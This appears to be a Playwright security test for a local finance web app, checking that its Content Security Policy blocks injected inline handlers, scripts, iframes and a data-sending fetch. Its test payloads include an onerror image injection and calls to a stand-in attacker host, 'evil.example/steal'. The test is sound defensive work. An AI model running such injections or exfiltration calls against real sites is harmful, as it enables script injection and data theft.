import asyncio, datetime
exec(open('/home/claude/test2/of2.py').read().replace('8766','8793').split("async def main():")[0])
import json as J
exec(open('/home/claude/test2/sec/prep.py').read())
async def main():
    async with async_playwright() as p:
        b=await p.chromium.launch(); ctx=await b.new_context(viewport={"width":393,"height":852},locale='pt-BR')
        SEED=FAKE+';Object.assign(window.firebase.__store,'+J.dumps({'users/u1/fin/2026-12':DOC})+');'
        async def gst(route): await route.fulfill(body=SEED if 'app-compat' in route.request.url else '', content_type='application/javascript')
        await ctx.route("https://www.gstatic.com/**", gst)
        await ctx.route("https://fake-worker.test/**", lambda r: r.fulfill(status=200, body=J.dumps(TX), content_type='application/json', headers={'access-control-allow-origin':'*'}))
        await ctx.route("https://evil.example/**", lambda r: r.fulfill(status=200, body='window.__E=1', content_type='application/javascript'))
        await prep(ctx)
        await ctx.add_init_script("Object.defineProperty(window,'FIN_CONFIG',{configurable:true,get(){return this.__c},set(v){v.worker='https://fake-worker.test';this.__c=v}});")
        pg=await ctx.new_page(); await pg.clock.install(time=datetime.datetime(2026,12,4,20,0,0))
        await pg.goto("http://127.0.0.1:8793/index.html"); await pg.wait_for_timeout(800); await pg.click("[data-signin]"); await pg.wait_for_timeout(2500)
        r=await pg.evaluate("""async()=>{
          document.body.insertAdjacentHTML('beforeend','<img src=x onerror="window.__P=1"><div onclick="window.__P=2" id=zz></div>');
          document.getElementById('zz').click();
          const s=document.createElement('script'); s.src='https://evil.example/x.js'; document.head.appendChild(s);
          const s2=document.createElement('script'); s2.textContent='window.__I=1'; document.head.appendChild(s2);
          let f='ok'; try{await fetch('https://evil.example/steal?d=1')}catch(e){f='bloqueado'}
          const fr=document.createElement('iframe'); fr.src='https://evil.example/'; document.body.appendChild(fr);
          await new Promise(r=>setTimeout(r,800));
          return {handlerInline:window.__P||null, scriptExterno:window.__E||null, scriptInline:window.__I||null, fetchExterno:f, violacoes:[...new Set(window.__V.map(v=>v.split(' ')[0]))]}
        }""")
        print(r); await b.close()
asyncio.run(main()); srv.shutdown()
